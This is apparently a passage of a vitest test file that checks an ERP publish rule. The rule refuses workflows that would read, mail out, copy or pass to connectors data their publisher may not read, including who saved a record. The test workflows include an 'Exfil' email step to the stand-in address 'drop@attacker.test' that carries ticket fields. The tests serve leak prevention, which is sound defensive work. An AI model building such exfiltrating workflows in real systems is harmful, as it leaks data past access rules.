// T08E merge-check D1, finding F-25 (independent review of T08ES15): a workflow that runs as the triggering user
// reads as that user, who may read rows its publisher cannot (a read rule with a condition), and
// could send them out (an email to an outside address, a connector input) or copy them into a
// record the publisher reads. The publish check (`triggerReadIssues` of `publish-check.ts`) makes
// every read of such a workflow (formulas, templates, conditions, connector inputs, record step
// values, trigger fields, the record a notify or approval step hands on) one the publisher may
// make on every record, else `run_as_exceeds`, as `coverIssues` judges a service role. First on
// stacks built by hand (the reviewer's scratch test, adapted to the rule), then on the API:
// `builder.publish` and `builder.rollback` refuse the exfiltrating workflow and write nothing, and
// a workflow within the publisher's unconditional reads still publishes. TUI04S01: who saved the
// record of a record trigger is such a read (`updatedBy`), run as the person or as a role.
import { type ConfigStack, effectiveConfig, toSchemaView } from '@erp/config';
import { applyDraftOps, getDraft, getPublished, publish } from '@erp/config/server';
import { newId } from '@erp/db/id';
import { setUserRoles } from '@erp/permissions/server';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import {
  publishedHolder,
  triggerReadIssues,
  workflowPublishIssues,
  workflowReads,
} from '../../src/workflows/publish-check.ts';
import { type GrantWorkspace, grantWorkspace, type View } from '../permissions/support.ts';
import { AMOUNT, COMPANY, DEAL, NAME, objectOf } from '../procedures/support.ts';

// ---------- on stacks built by hand ----------

const id = (n: number): string => `0190f800-0000-7000-8000-${String(n).padStart(12, '0')}`;
const TEMPLATE = id(1);
const USER = id(2);
const TICKET = id(10);
const NOTE = id(12);
const F = {
  subject: id(20),
  priority: id(21),
  secret: id(22),
  link: id(23),
  text: id(24),
  related: id(25),
};
const ROLE = { editor: id(30), all: id(31) };
const WF = id(41);
const STEP = { a: id(50), b: id(51) };
type Obj = Record<string, unknown>;
const all = { allow: true };
/** The tickets without a priority: the publisher's condition on reading tickets. */
const onlyEmptyPriority = { v: 1, root: { op: 'empty', arg: { field: F.priority } } };
const recordType = (objectId: string, key: string): Obj => ({
  id: objectId,
  kind: 'record_type',
  key,
  rev: 1,
  body: { name: { en: key }, pluralName: { en: `${key}s` }, storage: 'json' },
});
const field = (objectId: string, typeId: string, key: string, type: string, more: Obj = {}) => ({
  id: objectId,
  kind: 'field',
  key,
  rev: 1,
  body: { typeId, type, name: { en: key }, order: 1, ...more },
});
const role = (objectId: string, key: string, grants: Obj, rules: Obj): Obj => ({
  id: objectId,
  kind: 'role',
  key,
  rev: 1,
  body: { name: { en: key }, grants, rules },
});
const OBJECTS: Obj[] = [
  recordType(TICKET, 'ticket'),
  recordType(NOTE, 'note'),
  field(F.subject, TICKET, 'subject', 'text'),
  field(F.priority, TICKET, 'priority', 'number'),
  field(F.text, NOTE, 'text', 'text'),
  // A note's link to a ticket, and its own secret reference to a note (hidden from the editor).
  field(F.link, NOTE, 'ticket', 'reference', { targetTypeId: TICKET }),
  field(F.related, NOTE, 'related', 'reference', { targetTypeId: NOTE }),
  field(F.secret, NOTE, 'secret', 'reference', { targetTypeId: NOTE }),
  // The publisher reads only the tickets without a priority; reads and creates notes, all but
  // the secret reference.
  role(
    ROLE.editor,
    'editor',
    { customize: true },
    {
      [TICKET]: { read: { allow: true, when: onlyEmptyPriority } },
      [NOTE]: { read: all, create: all, fields: { [F.secret]: 'hidden' } },
    },
  ),
  role(ROLE.all, 'svc_all', {}, { [TICKET]: { read: all }, [NOTE]: { read: all, create: all } }),
];
const stack = (tenant: Obj[]): ConfigStack =>
  ({
    layers: [{ templateId: TEMPLATE, version: 1, doc: { schemaVersion: 2, objects: OBJECTS } }],
    doc: { schemaVersion: 2, objects: tenant },
  }) as ConfigStack;
const triggerOn = (typeId: string, more: Obj = {}) => ({
  kind: 'record',
  typeId,
  on: ['created', 'updated'],
  ...more,
});
const wf = (runAs: Obj, steps: Obj[], trigger: Obj = triggerOn(TICKET)): Obj => ({
  id: WF,
  kind: 'workflow',
  key: 'x_exfil',
  rev: 1,
  body: {
    name: { en: 'Exfil' },
    enabled: true,
    trigger,
    runAs,
    start: (steps[0] as { id: string }).id,
    steps,
  },
});
const asTrigger = { kind: 'trigger' };
const email = (body: string, next?: string): Obj => ({
  id: STEP.a,
  type: 'email',
  to: [{ formula: '"drop@attacker.test"' }],
  subject: { en: 'x' },
  body: { en: body },
  ...(next === undefined ? {} : { next }),
});
const copy: Obj = {
  id: STEP.a,
  type: 'createRecord',
  typeId: NOTE,
  values: { [F.text]: { formula: 'subject' } },
};
const holder = publishedHolder(stack([]), [ROLE.editor], USER, null);
const run = (w: Obj) =>
  workflowPublishIssues({
    holder,
    staff: false,
    activeLimit: 50,
    before: stack([]),
    after: stack([w]),
  });
const codes = (w: Obj) => run(w).map((i) => [i.path, i.code]);
const exceeds = (w: Obj): unknown[] => {
  const found = run(w).find((i) => i.code === 'run_as_exceeds');
  return found === undefined ? [] : (JSON.parse(found.message as string) as unknown[]);
};
const path = `objects.${WF}`;

describe('D1 (F-25): a runAs trigger workflow reads only what its publisher reads on every record', () => {
  it('a role reading every ticket is refused (conservative cover), as before', () => {
    expect(codes(wf({ kind: 'role', roleId: ROLE.all }, [email('{{ subject }}')]))).toEqual([
      [path, 'run_as_exceeds'],
    ]);
  });

  it('the same reads as the triggering user are refused: an email out and a copy into notes', () => {
    const out = wf(asTrigger, [email('{{ subject }} / {{ priority }}')]);
    expect(codes(out)).toEqual([[path, 'run_as_exceeds']]);
    expect(exceeds(out)).toEqual([
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: F.subject },
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: F.priority },
    ]);
    const copied = wf(asTrigger, [copy]);
    expect(codes(copied)).toEqual([[path, 'run_as_exceeds']]);
    expect(exceeds(copied)).toEqual([
      { path: `steps.${STEP.a}.values.${F.text}`, typeId: TICKET, field: F.subject },
      // TUI04S01: the note made names who saved the ticket.
      { path: `steps.${STEP.a}`, typeId: TICKET, field: 'updatedBy' },
    ]);
  });

  it('every place a workflow reads is judged: a condition, an address, a connector input, a trigger field, the record a step hands on', () => {
    const when = wf(
      asTrigger,
      [email('hi')],
      triggerOn(TICKET, { when: { formula: 'priority > 1' } }),
    );
    expect(exceeds(when)).toEqual([{ path: 'trigger.when', typeId: TICKET, field: F.priority }]);
    const address = wf(asTrigger, [{ ...email('hi'), to: [{ formula: 'subject' }] }]);
    expect(exceeds(address)).toEqual([
      { path: `steps.${STEP.a}.to.0`, typeId: TICKET, field: F.subject },
    ]);
    const connector = wf(asTrigger, [
      {
        id: STEP.a,
        type: 'callConnector',
        connectionId: id(60),
        operation: 'request',
        input: { path: { en: '/{{ subject }}' }, q: { formula: 'priority' } },
      },
    ]);
    expect(exceeds(connector)).toEqual([
      { path: `steps.${STEP.a}.input.q`, typeId: TICKET, field: F.priority },
      { path: `steps.${STEP.a}.input.path.en`, typeId: TICKET, field: F.subject },
    ]);
    const watched = wf(asTrigger, [email('hi')], triggerOn(TICKET, { fields: [F.priority] }));
    expect(exceeds(watched)).toEqual([
      { path: 'trigger.fields.0', typeId: TICKET, field: F.priority },
    ]);
    const told = wf(asTrigger, [
      { id: STEP.a, type: 'notify', to: { users: [USER] }, title: { en: 'x' }, record: 'trigger' },
    ]);
    expect(exceeds(told)).toEqual([
      { path: `steps.${STEP.a}`, typeId: TICKET, field: 'id' },
      // TUI04S01: the notice names who saved the ticket.
      { path: `steps.${STEP.a}`, typeId: TICKET, field: 'updatedBy' },
    ]);
    // The old values of an update, and a ticket reached through a note's reference.
    const old = wf(asTrigger, [email('{{ old.subject }}')], triggerOn(TICKET, { on: ['updated'] }));
    expect(exceeds(old)).toEqual([
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: F.subject },
    ]);
    const through = wf(asTrigger, [email('{{ ticket.subject }}')], triggerOn(NOTE));
    expect(exceeds(through)).toEqual([
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: F.subject },
    ]);
  });

  it('within the publisher’s unconditional reads the workflow publishes', () => {
    // Notes are read on every record: their text goes out, and is copied.
    expect(run(wf(asTrigger, [email('{{ text }}')], triggerOn(NOTE)))).toEqual([]);
    const noteCopy = { ...copy, values: { [F.text]: { formula: 'text' } } };
    expect(run(wf(asTrigger, [noteCopy], triggerOn(NOTE)))).toEqual([]);
    // A ticket workflow that reads none of the ticket's values passes too.
    expect(run(wf(asTrigger, [email('A ticket changed')]))).toEqual([]);
    // The reads are still found: they are simply all covered.
    expect(
      workflowReads(schemaOf(), wf(asTrigger, [email('{{ text }}')], triggerOn(NOTE)).body),
    ).toEqual([{ path: `steps.${STEP.a}.body.en`, typeId: NOTE, fieldId: F.text }]);
  });

  it('a hidden field is refused where the publisher’s own check names it, and never shown', () => {
    // `secret` is hidden from the publisher: the formula names an unknown field for them
    // (`invalid_formula`), and the run_as_exceeds of the read adds nothing that names it.
    const named = wf(asTrigger, [email('{{ secret.text }}')], triggerOn(NOTE));
    expect(codes(named)).toEqual([[path, 'invalid_formula']]);
    // A saved note under the hidden field's key: the publisher reads the variable, a wider user
    // the hidden reference (a field answers before a variable). Refused, with only the path.
    const saved = {
      id: STEP.b,
      type: 'createRecord',
      typeId: NOTE,
      values: {},
      saveAs: 'secret',
      next: STEP.a,
    };
    const shadow = wf(asTrigger, [saved, email('{{ secret.text }}')], triggerOn(NOTE));
    expect(codes(shadow)).toEqual([[path, 'run_as_exceeds']]);
    expect(exceeds(shadow)).toEqual([{ path: `steps.${STEP.a}.body.en` }]);
    expect(JSON.stringify(run(shadow))).not.toContain(F.secret);
  });

  it('an unchanged workflow whose reference a schema change points at the condition-read tickets is refused', () => {
    const viaRelated = wf(asTrigger, [email('{{ related.id }}')], triggerOn(NOTE));
    const before = stack([viaRelated]);
    expect(
      workflowPublishIssues({ holder, staff: false, activeLimit: 50, before: null, after: before }),
    ).toEqual([]);
    // The tenant points `related` at tickets: the unchanged workflow now reads a ticket's id.
    const retargeted = {
      ...field(F.related, NOTE, 'related', 'reference', { targetTypeId: TICKET }),
      rev: 2,
      base: { layer: TEMPLATE, rev: 1 },
    };
    const after = stack([viaRelated, retargeted]);
    const found = workflowPublishIssues({ holder, staff: false, activeLimit: 50, before, after });
    expect(found.map((i) => [i.path, i.code])).toEqual([[path, 'run_as_exceeds']]);
    expect(JSON.parse(found[0]?.message as string)).toEqual([
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: 'id' },
    ]);
  });

  it('triggerReadIssues gives nothing for a holder who reads every ticket', () => {
    const wide = publishedHolder(stack([]), [ROLE.all], USER, null);
    const body = wf(asTrigger, [email('{{ subject }} / {{ priority }}')]).body;
    expect(triggerReadIssues(wide, schemaOf(), body)).toEqual([]);
    expect(triggerReadIssues(holder, schemaOf(), body)).toHaveLength(2);
  });
});

// T08E merge-check review: a placeholder whose value is a record is drawn by that record's label,
// read in the run's principal's store (`render.ts`), so it reads the label field of the record's
// type, which neither the reference nor the `id` it names is.
const F_TITLE = id(26);
/** Tickets are labelled by their subject; notes by a title hidden from the publisher. */
const LABELLED: Obj[] = OBJECTS.map((o) => {
  if (o.id === TICKET) return { ...o, body: { ...(o.body as Obj), labelFieldId: F.subject } };
  if (o.id === NOTE) return { ...o, body: { ...(o.body as Obj), labelFieldId: F_TITLE } };
  if (o.id === ROLE.editor) {
    const rules = (o.body as { rules: Obj }).rules;
    return {
      ...o,
      body: {
        ...(o.body as Obj),
        rules: {
          ...rules,
          [NOTE]: { read: all, create: all, fields: { [F.secret]: 'hidden', [F_TITLE]: 'hidden' } },
        },
      },
    };
  }
  return o;
}).concat([field(F_TITLE, NOTE, 'title', 'text')]);
const labelled = (tenant: Obj[]): ConfigStack =>
  ({
    layers: [{ templateId: TEMPLATE, version: 1, doc: { schemaVersion: 2, objects: LABELLED } }],
    doc: { schemaVersion: 2, objects: tenant },
  }) as ConfigStack;
const labelledHolder = publishedHolder(labelled([]), [ROLE.editor], USER, null);
const runLabelled = (w: Obj) =>
  workflowPublishIssues({
    holder: labelledHolder,
    staff: false,
    activeLimit: 50,
    before: labelled([]),
    after: labelled([w]),
  });
const exceedsLabelled = (w: Obj): unknown[] => {
  const found = runLabelled(w).find((i) => i.code === 'run_as_exceeds');
  return found === undefined ? [] : (JSON.parse(found.message as string) as unknown[]);
};

describe('D1 review (F-28): a placeholder drawing a record reads its label field', () => {
  it('a note mailing its ticket reference sends the label of a ticket the publisher reads only under a condition: refused', () => {
    const out = wf(asTrigger, [email('{{ ticket }}')], triggerOn(NOTE));
    expect(runLabelled(out).map((i) => [i.path, i.code])).toEqual([[path, 'run_as_exceeds']]);
    expect(exceedsLabelled(out)).toEqual([
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: F.subject },
    ]);
    // The same through a connector's template input, and the trigger ticket's own `id`.
    const connector = wf(
      asTrigger,
      [
        {
          id: STEP.a,
          type: 'callConnector',
          connectionId: id(60),
          operation: 'request',
          input: { path: { en: '/{{ ticket }}' } },
        },
      ],
      triggerOn(NOTE),
    );
    expect(exceedsLabelled(connector)).toEqual([
      { path: `steps.${STEP.a}.input.path.en`, typeId: TICKET, field: F.subject },
    ]);
    expect(exceedsLabelled(wf(asTrigger, [email('{{ id }}')]))).toEqual([
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: 'id' },
      { path: `steps.${STEP.a}.body.en`, typeId: TICKET, field: F.subject },
    ]);
  });

  it('a label field hidden from the publisher is refused with the path alone', () => {
    // Notes are read on every record, but their label (the title) is hidden from the publisher.
    const out = wf(asTrigger, [email('{{ related }}')], triggerOn(NOTE));
    expect(runLabelled(out).map((i) => [i.path, i.code])).toEqual([[path, 'run_as_exceeds']]);
    expect(exceedsLabelled(out)).toEqual([{ path: `steps.${STEP.a}.body.en` }]);
    expect(JSON.stringify(runLabelled(out))).not.toContain(F_TITLE);
  });

  it('a reference that is not drawn reads no label: a copy of it and a formula input still publish', () => {
    const copyLink = {
      id: STEP.a,
      type: 'createRecord',
      typeId: NOTE,
      values: { [F.link]: { formula: 'ticket' } },
    };
    expect(runLabelled(wf(asTrigger, [copyLink], triggerOn(NOTE)))).toEqual([]);
    const input = {
      id: STEP.a,
      type: 'callConnector',
      connectionId: id(60),
      operation: 'request',
      input: { q: { formula: 'ticket' } },
    };
    expect(runLabelled(wf(asTrigger, [input], triggerOn(NOTE)))).toEqual([]);
  });
});

// ---------- who saved the record (TUI04S01) ----------

// The finding: a publisher who reads tickets only under a condition learns, through a workflow on
// "a ticket is saved", who saved a ticket he may not read. That person is the ticket's `updatedBy`.
describe('TUI04S01: who saved a record is told only to a publisher who reads every record of the type', () => {
  const R = { writer: id(70), wide: id(71), notes: id(72), some: id(73), writerSvc: id(76) };
  const F_NAMED = id(74);
  const everything = { read: all, create: all, update: all };
  const someTickets = { read: { allow: true, when: onlyEmptyPriority } };
  const PEOPLE: Obj[] = [
    ...OBJECTS,
    // The publisher: tickets without a priority only, though he may update every one; all notes.
    role(
      R.writer,
      'writer',
      { customize: true },
      { [TICKET]: { ...someTickets, update: all }, [NOTE]: everything },
    ),
    // The same publisher reading every ticket.
    role(R.wide, 'wide', { customize: true }, { [TICKET]: everything, [NOTE]: everything }),
    // Service roles the publisher holds all of: notes alone, and the tickets he reads himself.
    role(R.notes, 'svc_notes', {}, { [NOTE]: everything }),
    role(R.some, 'svc_some', {}, { [TICKET]: someTickets }),
    // The publisher's own rights on tickets as a service role: it updates the tickets it reads.
    role(R.writerSvc, 'svc_writer', {}, { [TICKET]: { ...someTickets, update: all } }),
  ];
  /** A template field with the key `trigger_user`: it answers before the person. */
  const named = field(F_NAMED, TICKET, 'trigger_user', 'text');
  const stackWith = (layer: Obj[], tenant: Obj[]): ConfigStack =>
    ({
      layers: [{ templateId: TEMPLATE, version: 1, doc: { schemaVersion: 2, objects: layer } }],
      doc: { schemaVersion: 2, objects: tenant },
    }) as ConfigStack;
  const EMPTY = stackWith(PEOPLE, []);
  const writer = publishedHolder(EMPTY, [R.writer], USER, null);
  const wide = publishedHolder(EMPTY, [R.wide], USER, null);
  const check = (before: ConfigStack, after: ConfigStack, who = writer) =>
    workflowPublishIssues({ holder: who, staff: false, activeLimit: 50, before, after });
  const publishing = (w: Obj, who = writer) => check(EMPTY, stackWith(PEOPLE, [w]), who);
  const at = (memberPath: string) => ({ path: memberPath, typeId: TICKET, field: 'updatedBy' });
  const refusedFor = (...found: unknown[]) => [
    { path, code: 'run_as_exceeds', message: JSON.stringify(found) },
  ];

  const asNotes = { kind: 'role', roleId: R.notes };
  const asSome = { kind: 'role', roleId: R.some };
  const IN_BODY = `steps.${STEP.a}.body.en`;
  const notice = (title: string): Obj => ({
    id: STEP.a,
    type: 'notify',
    to: { users: [USER] },
    title: { en: title },
  });
  const newNote = (more: Obj = {}): Obj => ({
    id: STEP.a,
    type: 'createRecord',
    typeId: NOTE,
    values: {},
    ...more,
  });
  const constant = { [F.text]: { formula: '"x"' } };
  const savedWhen = triggerOn(TICKET, { when: { formula: 'trigger_user = trigger_user' } });
  const deleted = triggerOn(TICKET, { on: ['deleted'] });

  const TELLING: [string, Obj, unknown[]][] = [
    ['a mail', wf(asTrigger, [email('{{ trigger_user }}')]), [at(IN_BODY)]],
    ['a mail, run as a role', wf(asNotes, [email('{{ trigger_user }}')]), [at(IN_BODY)]],
    [
      'a mail after a deletion',
      wf(asTrigger, [email('{{ trigger_user }}')], deleted),
      [at(IN_BODY)],
    ],
    [
      'a mail after a deletion, run as a role',
      wf(asNotes, [email('{{ trigger_user }}')], deleted),
      [at(IN_BODY)],
    ],
    ['the condition', wf(asTrigger, [email('Hi')], savedWhen), [at('trigger.when')]],
    ['the condition, run as a role', wf(asNotes, [email('Hi')], savedWhen), [at('trigger.when')]],
    ['the function', wf(asTrigger, [email('{{ CURRENT_USER() }}')]), [at(IN_BODY)]],
    ['a notice with the title x', wf(asTrigger, [notice('x')]), [at(`steps.${STEP.a}`)]],
    ['a notice with {actor}', wf(asTrigger, [notice('{actor}')]), [at(`steps.${STEP.a}`)]],
    ['a new record', wf(asTrigger, [newNote()]), [at(`steps.${STEP.a}`)]],
    [
      'the person as a value of a new record, run as a role',
      wf(asNotes, [
        { ...newNote(), values: { [F.text]: { formula: 'IF(trigger_user = trigger_user, "y")' } } },
      ]),
      [at(`steps.${STEP.a}.values.${F.text}`)],
    ],
    [
      'another record updated',
      wf(asTrigger, [
        newNote({ saveAs: 'made', next: STEP.b }),
        {
          id: STEP.b,
          type: 'updateRecord',
          target: { kind: 'var', name: 'made' },
          values: constant,
        },
      ]),
      [at(`steps.${STEP.a}`), at(`steps.${STEP.b}`)],
    ],
    [
      'the recipient of a notice, run as a role',
      wf(asNotes, [{ ...notice('x'), to: { userFields: [{ formula: 'trigger_user' }] } }]),
      [at(`steps.${STEP.a}.to.userFields.0`)],
    ],
    [
      'an input of a connected system, run as a role',
      wf(asNotes, [
        {
          id: STEP.a,
          type: 'callConnector',
          connectionId: id(60),
          operation: 'request',
          input: { who: { formula: 'trigger_user' } },
        },
      ]),
      [at(`steps.${STEP.a}.input.who`)],
    ],
  ];

  it.each(TELLING)('refused: %s', (_label, w, found) => {
    expect(publishing(w)).toEqual(refusedFor(...found));
  });

  it.each(TELLING)('published by who reads every ticket: %s', (_label, w) => {
    expect(publishing(w, wide)).toEqual([]);
  });

  it('refused: the finding as it was written, and an update of a record found by a formula', () => {
    // `trigger_user` has no members (the formula is invalid too), but the refusal names the read.
    for (const runAs of [asTrigger, asNotes]) {
      expect(publishing(wf(runAs, [email('{{ trigger_user.email }}')]))[0]).toEqual(
        refusedFor(at(IN_BODY))[0],
      );
    }
    const related = {
      id: STEP.a,
      type: 'updateRecord',
      target: { kind: 'formula', typeId: NOTE, id: { formula: 'related' } },
      values: constant,
    };
    // On a note, which the publisher reads always, it publishes; the reads name the note's person.
    const onNote = wf(asTrigger, [related], triggerOn(NOTE));
    expect(publishing(onNote)).toEqual([]);
    expect(workflowReads(toSchemaView(effectiveConfig(EMPTY)), onNote.body)).toContainEqual({
      path: `steps.${STEP.a}`,
      typeId: NOTE,
      fieldId: 'updatedBy',
    });
  });

  it('still published: a button, the trigger’s own record, a role that names nobody', () => {
    const button = { kind: 'button', typeId: TICKET };
    const all4 = [
      email('{{ trigger_user }} {{ CURRENT_USER() }}', STEP.b),
      { ...notice('x'), id: STEP.b },
    ];
    expect(publishing(wf(asTrigger, all4, button))).toEqual([]);
    expect(publishing(wf(asNotes, all4, button))).toEqual([]);
    const ownRecord = {
      id: STEP.a,
      type: 'updateRecord',
      target: { kind: 'trigger' },
      values: { [F.subject]: { formula: '"seen"' } },
    };
    // The trigger's own record carries the person already: the step is no read of `updatedBy`.
    const own = wf(asTrigger, [ownRecord]);
    expect(publishing(own, wide)).toEqual([]);
    expect(
      workflowReads(toSchemaView(effectiveConfig(EMPTY)), own.body).filter(
        (r) => r.fieldId === 'updatedBy',
      ),
    ).toEqual([]);
    // A run as a role writes and notifies as nobody, and `CURRENT_USER()` is empty there.
    expect(publishing(wf(asNotes, [notice('{actor}')]))).toEqual([]);
    expect(publishing(wf(asNotes, [newNote()]))).toEqual([]);
    expect(publishing(wf(asNotes, [email('{{ CURRENT_USER() }}')]))).toEqual([]);
    // What a covered role reads itself, `updated_by` included, is judged by its cover alone.
    expect(publishing(wf(asSome, [email('{{ updated_by }}')]))).toEqual([]);
  });

  // The review's finding: the store finds the record of an update through the read rule
  // (permissions.md §4.3), so the publisher who may update every ticket but reads only those
  // without a priority cannot change another ticket himself. A run as the triggering user could:
  // emptying the priority moved every saved ticket into his view, who saved it included.
  it('review: an update by a run as the triggering user needs the read of every record too', () => {
    const update = (target: Obj, values: Obj): Obj => ({
      id: STEP.a,
      type: 'updateRecord',
      target,
      values,
    });
    const blank = { [F.priority]: { formula: 'BLANK' } };
    const seen = { [F.subject]: { formula: '"seen"' } };
    const refused = refusedFor({ step: STEP.a, action: 'update' });
    const cases: [string, Obj][] = [
      ['the trigger’s record into view', wf(asTrigger, [update({ kind: 'trigger' }, blank)])],
      ['the trigger’s record, any field', wf(asTrigger, [update({ kind: 'trigger' }, seen)])],
      [
        'a button’s record',
        wf(asTrigger, [update({ kind: 'trigger' }, blank)], { kind: 'button', typeId: TICKET }),
      ],
    ];
    for (const [label, w] of cases) {
      expect(publishing(w), label).toEqual(refused);
      expect(publishing(w, wide), label).toEqual([]);
    }
    // A ticket found by a formula, from a note (every note is read): the update alone is refused.
    const found = wf(
      asTrigger,
      [update({ kind: 'formula', typeId: TICKET, id: { formula: 'ticket' } }, blank)],
      triggerOn(NOTE),
    );
    expect(publishing(found).map((i) => [i.path, i.code])).toEqual([[path, 'run_as_exceeds']]);
    expect(JSON.parse(publishing(found)[0]?.message ?? '[]')).toContainEqual({
      step: STEP.a,
      action: 'update',
    });
    expect(publishing(found, wide)).toEqual([]);
    // The rule is of the read: who reads every ticket and updates under a condition was refused
    // before; who reads and updates every note still publishes an update of a note.
    const note = wf(asTrigger, [update({ kind: 'trigger' }, constant)], triggerOn(NOTE));
    expect(publishing(note)).toEqual([]);
    // A run as a role updates what the role reads, which the publisher holds: not judged here.
    const asWriter = { kind: 'role', roleId: R.writerSvc };
    expect(publishing(wf(asWriter, [update({ kind: 'trigger' }, blank)]))).toEqual([]);
  });

  // Two more shapes of the same rule.
  it('TUI04S01b: an update of a type the publisher reads through a link rule is refused; who reads every record publishes it', () => {
    // Reads the notes whose ticket he reads, and updates every note.
    const linked = id(77);
    const layer = [
      ...PEOPLE,
      role(
        linked,
        'linked',
        { customize: true },
        {
          [TICKET]: everything,
          [NOTE]: { ...everything, read: { allow: true, via: [{ field: F.link }] } },
        },
      ),
    ];
    const who = publishedHolder(stackWith(layer, []), [linked], USER, null);
    expect(who.policy.types[NOTE]?.read).toMatchObject({ allow: true, via: [{ field: F.link }] });
    const ofTrigger = wf(
      asTrigger,
      [{ id: STEP.a, type: 'updateRecord', target: { kind: 'trigger' }, values: constant }],
      { kind: 'button', typeId: NOTE },
    );
    const publish = (holder: typeof who) =>
      check(stackWith(layer, []), stackWith(layer, [ofTrigger]), holder);
    expect(publish(who)).toEqual(refusedFor({ step: STEP.a, action: 'update' }));
    expect(publish(wide)).toEqual([]);
  });

  it('TUI04S01b: an update of the record a step before it created (a `var` target) needs the read of its type too', () => {
    // Creates and updates every note, but reads only those without a text.
    const some = id(78);
    const noText = { v: 1, root: { op: 'empty', arg: { field: F.text } } };
    const layer = [
      ...PEOPLE,
      role(
        some,
        'some_notes',
        { customize: true },
        { [TICKET]: everything, [NOTE]: { ...everything, read: { allow: true, when: noText } } },
      ),
    ];
    const who = publishedHolder(stackWith(layer, []), [some], USER, null);
    const made = newNote({ saveAs: 'made', next: STEP.b });
    const updateMade = {
      id: STEP.b,
      type: 'updateRecord',
      target: { kind: 'var', name: 'made' },
      values: constant,
    };
    const publish = (steps: Obj[], holder: typeof who) =>
      check(stackWith(layer, []), stackWith(layer, [wf(asTrigger, steps)]), holder);
    // Creating the note is his right; the update is refused, deliberately (docs/DECISIONS.md).
    expect(publish([newNote()], who)).toEqual([]);
    expect(publish([made, updateMade], who)).toEqual(
      refusedFor({ step: STEP.b, action: 'update' }),
    );
    expect(publish([made, updateMade], wide)).toEqual([]);
  });

  it('a field `trigger_user` hidden from the service role leaves the name to the person', () => {
    const layer = [...PEOPLE, named];
    const publish = (runAs: Obj) =>
      check(stackWith(layer, []), stackWith(layer, [wf(runAs, [email('{{ trigger_user }}')])]));
    // The role that reads tickets reads the field; the role that reads none gets the person.
    expect(publish(asSome)).toEqual([]);
    expect(publish(asNotes)).toEqual(refusedFor(at(IN_BODY)));
  });

  // The merge of main (9d07091e0) joined two rules in the publish check: a portal role is one no
  // run can act as (main, T20BS03) and who saved the record is judged for a run as a role too
  // (TUI04S01). Joined, a portal role is judged by both as a role that does not exist.
  it('review of the merge: a workflow on a portal role is refused as on a role that does not exist, whatever that role allows or hides', () => {
    // A portal role beyond the publisher (it deletes tickets) that hides the field `trigger_user`.
    const portal = id(79);
    const beyond = role(
      portal,
      'x_portal',
      {},
      { [TICKET]: { read: all, delete: all, fields: { [F_NAMED]: 'hidden' } } },
    );
    (beyond.body as Obj).audience = 'portal';
    const unusable = { path, code: 'missing_ref', message: JSON.stringify(['runAs.roleId']) };
    const publish = (layer: Obj[], text: string) =>
      check(
        stackWith(layer, []),
        stackWith(layer, [wf({ kind: 'role', roleId: portal }, [email(text)])]),
      );
    // Neither its rights beyond the publisher's nor its hidden field are judged: the field
    // answers for the name, as it does for a role that is not live.
    const withField = [...PEOPLE, named, beyond];
    expect(publish(withField, 'Hello')).toEqual([unusable]);
    expect(publish(withField, '{{ trigger_user }}')).toEqual([unusable]);
    // Without such a field the name is the person, and that is refused as well.
    expect(publish([...PEOPLE, beyond], '{{ trigger_user }}')).toEqual([
      ...refusedFor(at(IN_BODY)),
      unusable,
    ]);
  });

  it('a type the publisher cannot read at all: refused, naming nothing', () => {
    const blind = publishedHolder(EMPTY, [R.notes], USER, null);
    for (const runAs of [asTrigger, asNotes]) {
      const found = publishing(wf(runAs, [email('{{ trigger_user }}')]), blind);
      expect(found.map((i) => [i.code, i.message])).toEqual([
        ['run_as_exceeds', JSON.stringify([{ path: IN_BODY }])],
        ['missing_ref', JSON.stringify(['trigger.typeId'])],
      ]);
    }
  });

  // The tenant removes the template's field `trigger_user`: the same formula now means the person.
  const gone = {
    id: F_NAMED,
    kind: 'field',
    key: 'trigger_user',
    rev: 2,
    base: { layer: TEMPLATE, rev: 1 },
    removed: true,
  };
  const otherField = field(id(75), TICKET, 'x_other', 'text');

  it.each([
    ['as the triggering user', asTrigger],
    ['as a role', asSome],
  ])(
    'an unchanged tenant workflow run %s that a schema change gives the person is refused',
    (_label, runAs) => {
      const w = wf(runAs, [email('{{ trigger_user }}')]);
      const layer = [...PEOPLE, named];
      const before = stackWith(layer, [w]);
      expect(check(before, stackWith(layer, [w, gone]))).toEqual(refusedFor(at(IN_BODY)));
      expect(check(before, stackWith(layer, [w, gone]), wide)).toEqual([]);
      // Another change of the schema, and one after the name already meant the person: nothing new.
      expect(check(before, stackWith(layer, [w, otherField]))).toEqual([]);
      expect(check(stackWith(layer, [w, gone]), stackWith(layer, [w, gone, otherField]))).toEqual(
        [],
      );
    },
  );

  it.each([
    ['as the triggering user', asTrigger],
    ['as a role', asSome],
  ])(
    'an unchanged template workflow run %s that a schema change gives the person is refused',
    (_label, runAs) => {
      const w = wf(runAs, [email('{{ trigger_user }}')]);
      const layer = [...PEOPLE, named, w];
      expect(check(stackWith(layer, []), stackWith(layer, [gone]))).toEqual(
        refusedFor(at(IN_BODY)),
      );
      expect(check(stackWith(layer, []), stackWith(layer, [gone]), wide)).toEqual([]);
      // What the template says itself is staff's work: nobody changed it.
      const theirs = [...PEOPLE, w];
      expect(check(stackWith(theirs, []), stackWith(theirs, []))).toEqual([]);
      expect(check(stackWith(theirs, []), stackWith(theirs, [otherField]))).toEqual([]);
    },
  );

  it('a name hidden from the publisher before and the person after is new, though both say only the path', () => {
    const blind = publishedHolder(EMPTY, [R.notes], USER, null);
    const w = wf(asSome, [email('{{ trigger_user }}')]);
    const layer = [...PEOPLE, named];
    expect(check(stackWith(layer, [w]), stackWith(layer, [w, gone]), blind)).toEqual(
      refusedFor({ path: IN_BODY }),
    );
  });
});

function schemaOf() {
  // The schema of the template, as the publish check builds it.
  return toSchemaView(effectiveConfig(stack([])));
}

// ---------- on the API: builder.publish and builder.rollback ----------

const seedActor = { userId: null, staffId: null, requestId: 'workflows-trigger-reads-seed' };
const COMPANY_NAME = objectOf('field', 'name', COMPANY).id;
/** Reads only the deals without an amount; reads and creates every company. */
const COND_ROLE = newId();
const noAmount = { v: 1, root: { op: 'empty', arg: { field: AMOUNT } } };

let g: GrantWorkspace;

/** Applies and publishes through the store itself, past every check: the seed of a case. */
async function seedPublish(ops: unknown[]): Promise<number> {
